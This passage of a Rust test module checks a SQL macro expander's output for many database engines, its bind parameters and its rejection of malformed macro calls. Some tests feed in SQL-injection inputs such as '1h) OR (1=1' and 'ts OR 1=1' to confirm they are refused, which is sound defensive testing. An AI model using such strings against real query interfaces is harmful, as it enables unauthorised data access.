                "SELECT n FROM m WHERE n >= $__unixEpochNanoFrom() AND n <= $__unixEpochNanoTo()",
                "SELECT $__unixEpochGroup(u, 1d) AS t, count(*) FROM m GROUP BY 1",
                "SELECT $__unixEpochGroupAlias(u, 30m), count(*) FROM m GROUP BY 1",
            ] {
                with_vars(sql, engine, &vars).unwrap_or_else(|e| panic!("{engine:?} rejected {sql}: {e}"));
            }
        }
    }

    #[test]
    fn time_columns_and_groups_per_engine() {
        let expect = |engine: Engine, sql: &str, want: &str| {
            assert_eq!(accepted(sql, engine).sql, want, "{engine:?}: {sql}");
        };
        let p = Engine::Postgres;
        expect(p, "SELECT $__time(ts) FROM m", "SELECT ts AS \"time\" FROM m");
        expect(p, "SELECT $__timeEpoch(ts) FROM m", "SELECT extract(epoch from ts) AS \"time\" FROM m");
        expect(
            p,
            "SELECT $__timeGroupAlias(ts, 1h) FROM m GROUP BY 1",
            "SELECT to_timestamp(floor(extract(epoch from ts) / 3600) * 3600) AS \"time\" FROM m GROUP BY 1",
        );
        expect(p, "SELECT $__unixEpochGroup(u, '5m') FROM m", "SELECT FLOOR(u / 300) * 300 FROM m");
        expect(Engine::MySql, "SELECT $__time(ts) FROM m", "SELECT ts AS `time` FROM m");
        expect(
            Engine::MySql,
            "SELECT $__timeGroup(ts, 1d) FROM m",
            "SELECT FROM_UNIXTIME(FLOOR(UNIX_TIMESTAMP(ts) / 86400) * 86400) FROM m",
        );
        expect(
            Engine::MsSql,
            "SELECT $__timeEpoch(ts) FROM m",
            "SELECT DATEDIFF_BIG(second, '1970-01-01', ts) AS [time] FROM m",
        );
        expect(
            Engine::MsSql,
            "SELECT $__timeGroup(ts, 1h) FROM m",
            "SELECT DATEADD(second, CAST(CAST(FLOOR(CAST(DATEDIFF_BIG(second, '1970-01-01', ts) AS float) / 3600) * 3600 \
             AS bigint) % 86400 AS int), DATEADD(day, CAST(CAST(FLOOR(CAST(DATEDIFF_BIG(second, '1970-01-01', ts) \
             AS float) / 3600) * 3600 AS bigint) / 86400 AS int), CAST('1970-01-01' AS datetime2))) FROM m",
        );
        expect(
            Engine::ClickHouse,
            "SELECT $__timeGroupAlias(ts, 1m) FROM m",
            "SELECT toDateTime(intDiv(toUnixTimestamp(ts), 60) * 60, 'UTC') AS `time` FROM m",
        );
        expect(Engine::ClickHouse, "SELECT $__unixEpochGroup(u, 1m) FROM m", "SELECT intDiv(u, 60) * 60 FROM m");
        expect(
            Engine::DataFusion,
            "SELECT $__timeGroup(time, 1m) FROM m",
            "SELECT date_bin(INTERVAL '60 seconds', time, TIMESTAMP '1970-01-01T00:00:00Z') FROM m",
        );
        expect(
            Engine::Oracle,
            "SELECT $__timeEpoch(ts) FROM m",
            "SELECT ROUND((CAST(ts AS DATE) - DATE '1970-01-01') * 86400) AS \"time\" FROM m",
        );
        expect(
            Engine::BigQuery,
            "SELECT $__timeGroup(ts, 1h) FROM m",
            "SELECT TIMESTAMP_SECONDS(CAST(FLOOR(UNIX_SECONDS(ts) / 3600) * 3600 AS INT64)) FROM m",
        );
        expect(Engine::Snowflake, "SELECT $__timeGroup(ts, 1h) FROM m", "SELECT TIME_SLICE(ts, 3600, 'SECOND') FROM m");
        expect(
            Engine::Databricks,
            "SELECT $__timeGroupAlias(ts, 1h) FROM m",
            "SELECT timestamp_seconds(floor(unix_timestamp(ts) / 3600) * 3600) AS `time` FROM m",
        );
        let sqlite = accepted("SELECT $__timeGroup(am, 1h) FROM e", Engine::Sqlite).sql;
        assert!(sqlite.starts_with("SELECT datetime(((CASE WHEN typeof(am)"), "{sqlite}");
        assert!(sqlite.ends_with(" % 3600) + 3600) % 3600), 'unixepoch') FROM e"), "{sqlite}");
        // Rounded down also before 1970, where SQLite's `/` would round toward zero.
        expect(
            Engine::Sqlite,
            "SELECT $__unixEpochGroup(u, 60) FROM m",
            "SELECT (CAST(u AS INTEGER) - ((CAST(u AS INTEGER) % 60) + 60) % 60) FROM m",
        );
        // Names count only in the engine's own quotes; inside them `--`, `;` and `*/` are text.
        let column = |sql: &str, engine: Engine| {
            let vars = BTreeMap::new();
            prepare(sql, engine, &ctx(&vars)).map(|p| p.sql).map_err(|e| e.reason)
        };
        assert_eq!(
            column("SELECT $__time(\"a -- b; c */ d\") FROM m", Engine::Postgres),
            Ok("SELECT \"a -- b; c */ d\" AS \"time\" FROM m".to_string())
        );
        assert_eq!(
            column("SELECT $__timeGroup([a -- b], 1h) FROM m", Engine::MsSql).map(|s| s.contains("[a -- b]")),
            Ok(true)
        );
        assert_eq!(
            column("SELECT $__time(`a -- b`) FROM m", Engine::MySql),
            Ok("SELECT `a -- b` AS `time` FROM m".into())
        );
        for (sql, engine) in [
            ("SELECT $__time(`a -- b`) FROM m", Engine::Postgres),
            ("SELECT $__time(`a`) FROM m", Engine::Postgres),
            ("SELECT $__time([a]) FROM m", Engine::Postgres),
            ("SELECT $__time(\"a\") FROM m", Engine::MySql),
            ("SELECT $__time(\"a\") FROM m", Engine::BigQuery),
            ("SELECT $__time(`a`) FROM m", Engine::MsSql),
            ("SELECT $__time(`a\\` FROM m", Engine::ClickHouse),
            ("SELECT * FROM m WHERE $__timeFilter(`ts`)", Engine::Postgres),
        ] {
            assert!(column(sql, engine).is_err(), "{engine:?} accepted {sql}");
        }
        // Quoted names stay as written; the same group twice is the same text, so GROUP BY matches.
        let p = accepted("SELECT $__timeGroup(\"Zeit punkt\", 1h) FROM m GROUP BY $__timeGroup(\"Zeit punkt\", 1h)", p);
        assert_eq!(
            p.sql,
            "SELECT to_timestamp(floor(extract(epoch from \"Zeit punkt\") / 3600) * 3600) FROM m \
             GROUP BY to_timestamp(floor(extract(epoch from \"Zeit punkt\") / 3600) * 3600)"
        );
        assert!(p.binds.is_empty(), "intervals are checked numbers in the text, not values");
    }

    #[test]
    fn unix_epoch_filters_bind_seconds_and_nanoseconds() {
        // The test range is 1,000 ms to 61,000 ms.
        let p = accepted("SELECT * FROM m WHERE $__unixEpochFilter(u)", Engine::Postgres);
        assert_eq!(p.sql, "SELECT * FROM m WHERE (u >= $1 AND u <= $2)");
        assert_eq!(p.binds, [Bind::Int(1), Bind::Int(61)]);
        let p = accepted("SELECT * FROM m WHERE $__unixEpochNanoFilter(n)", Engine::MySql);
        assert_eq!(p.sql, "SELECT * FROM m WHERE (n >= ? AND n <= ?)");
        assert_eq!(p.binds, [Bind::Int(1_000_000_000), Bind::Int(61_000_000_000)]);
        let p = accepted("SELECT $__unixEpochFrom(), $__unixEpochTo, $__unixEpochNanoFrom()", Engine::MsSql);
        assert_eq!(p.sql, "SELECT @P1, @P2, @P3");
        assert_eq!(p.binds, [Bind::Int(1), Bind::Int(61), Bind::Int(1_000_000_000)]);
        let p = accepted("SELECT * FROM m WHERE $__unixEpochFilter(u)", Engine::ClickHouse);
        assert_eq!(p.sql, "SELECT * FROM m WHERE (u >= {p1:Int64} AND u <= {p2:Int64})");
    }

    #[test]
    fn group_intervals_are_checked_durations() {
        let vars = BTreeMap::from([
            ("bucket".to_string(), json!("6h")),
            ("schlecht".to_string(), json!("1h) OR (1=1")),
            ("liste".to_string(), json!(["1h", "2h"])),
            ("zahl".to_string(), json!(120)),
        ]);
        let group =
            |interval: &str| with_vars(&format!("SELECT $__timeGroup(ts, {interval}) FROM m"), Engine::Postgres, &vars);
        let seconds = |interval: &str| {
            let p = group(interval).unwrap_or_else(|e| panic!("{interval}: {e}"));
            p.sql.split(" / ").nth(1).and_then(|r| r.split(')').next()).unwrap().to_string()
        };
        assert_eq!(seconds("1h"), "3600");
        assert_eq!(seconds("'15m'"), "900");
        assert_eq!(seconds("90"), "90");
        assert_eq!(seconds("1w"), "604800");
        assert_eq!(seconds("250ms"), "1", "at least a second");
        assert_eq!(seconds("$__interval"), "30");
        assert_eq!(seconds("$bucket"), "21600");
        assert_eq!(seconds("${bucket}"), "21600");
        assert_eq!(seconds("$zahl"), "120");
        for bad in ["1 hour", "1M", "0s", "-1h", "1h OR 1=1", "(1)", "now()", "11y", "$__interval_ms", "''"] {
            let e = group(bad).unwrap_err();
            assert_eq!(e.reason, "sql.macro_interval", "{bad}: {e}");
        }
        for bad_value in ["$schlecht", "$liste"] {
            let e = group(bad_value).unwrap_err();
            assert_eq!(e.reason, "sql.macro_interval_variable", "{bad_value}: {e}");
        }
        assert_eq!(group("$fehlt").unwrap_err().reason, "sql.variable_missing");
    }

    #[test]
    fn group_fills_and_wrong_calls() {
        let reason = |sql: &str| {
            let vars = BTreeMap::new();
            prepare(sql, Engine::Postgres, &ctx(&vars)).unwrap_err().reason
        };
        let fill = |sql: &str| accepted(sql, Engine::Postgres).fill;
        let at = |mode| Some(Fill { step_ms: 3_600_000, mode, from: 1_000, to: 61_000 });
        assert_eq!(fill("SELECT $__timeGroup(ts, 1h) FROM m"), None);
        assert_eq!(fill("SELECT $__timeGroup(ts, 1h, NULL) FROM m"), at(FillMode::Null));
        assert_eq!(fill("SELECT $__timeGroupAlias(ts, 1h, previous) FROM m"), at(FillMode::Previous));
        assert_eq!(fill("SELECT $__timeGroupAlias(ts, 1h, -2.5) FROM m"), at(FillMode::Value(-2.5)));
        assert_eq!(reason("SELECT $__timeGroup(ts, 1h, 'x') FROM m"), "sql.macro_fill");
        assert_eq!(reason("SELECT $__timeGroup(ts, 1h, 1e9) FROM m"), "sql.macro_fill");
        assert_eq!(reason("SELECT $__timeGroup(ts) FROM m"), "sql.macro_arguments");
        assert_eq!(reason("SELECT $__timeGroup FROM m"), "sql.macro_arguments");
        assert_eq!(reason("SELECT $__time(a, b) FROM m"), "sql.macro_arguments");
        assert_eq!(reason("SELECT $__unixEpochGroup(u, 1h, 0) FROM m"), "sql.macro_arguments");
        assert_eq!(reason("SELECT $__timeGroup(ts, 1h FROM m"), "sql.unclosed_macro");
        assert_eq!(reason("SELECT $__time(ts OR 1=1) FROM m"), "sql.macro_column");
        assert_eq!(reason("SELECT $__timeGroup(now(), 1h) FROM m"), "sql.macro_column");
        assert_eq!(reason("SELECT $__unixEpochFilter('x') FROM m"), "sql.macro_column");
        // A comma inside a quoted name does not split the arguments.
        let p = accepted("SELECT $__time(\"a,b\") FROM m", Engine::Postgres);
        assert_eq!(p.sql, "SELECT \"a,b\" AS \"time\" FROM m");
    }

    #[test]
    fn placeholders_can_be_cast_to_the_type_the_database_expects() {
        let vars = BTreeMap::from([("bucket".to_string(), json!("1h"))]);
        let p = with_vars(
            "SELECT date_bin($bucket::interval, ts, timestamptz '2000-01-01') FROM m WHERE n = $bucket",
            Engine::Postgres,
            &vars,
        )
        .unwrap();
        assert_eq!(p.sql, "SELECT date_bin($1::interval, ts, timestamptz '2000-01-01') FROM m WHERE n = $2");
        let casts = BTreeMap::from([(1, ("text", "interval".to_string()))]);
        assert_eq!(
            p.with_casts(Engine::Postgres, &casts).unwrap(),
            "SELECT date_bin(CAST(CAST($1 AS text) AS interval)::interval, ts, timestamptz '2000-01-01') FROM m \
             WHERE n = $2"
        );
        // A `$1` in a string is text, not a placeholder; only Kalzit's own placeholders change.
        let p = with_vars("SELECT '$1', $bucket::int", Engine::Postgres, &vars).unwrap();
        let casts = BTreeMap::from([(1, ("text", "integer".to_string()))]);
        assert_eq!(
            p.with_casts(Engine::Postgres, &casts).unwrap(),
            "SELECT '$1', CAST(CAST($1 AS text) AS integer)::int"
        );
    }

    #[test]
    fn durations() {
        assert_eq!(duration_ms("30s"), Some(30_000));
        assert_eq!(duration_ms(" '1d' "), Some(86_400_000));
        assert_eq!(duration_ms("1y"), Some(365 * 86_400_000));
        assert_eq!(duration_ms("10y"), Some(MAX_GROUP_MS));
        assert_eq!(duration_ms("999999999999999h"), None);
        assert_eq!(duration_ms("1.5h"), None);
        assert_eq!(duration_ms("h"), None);
    }
}
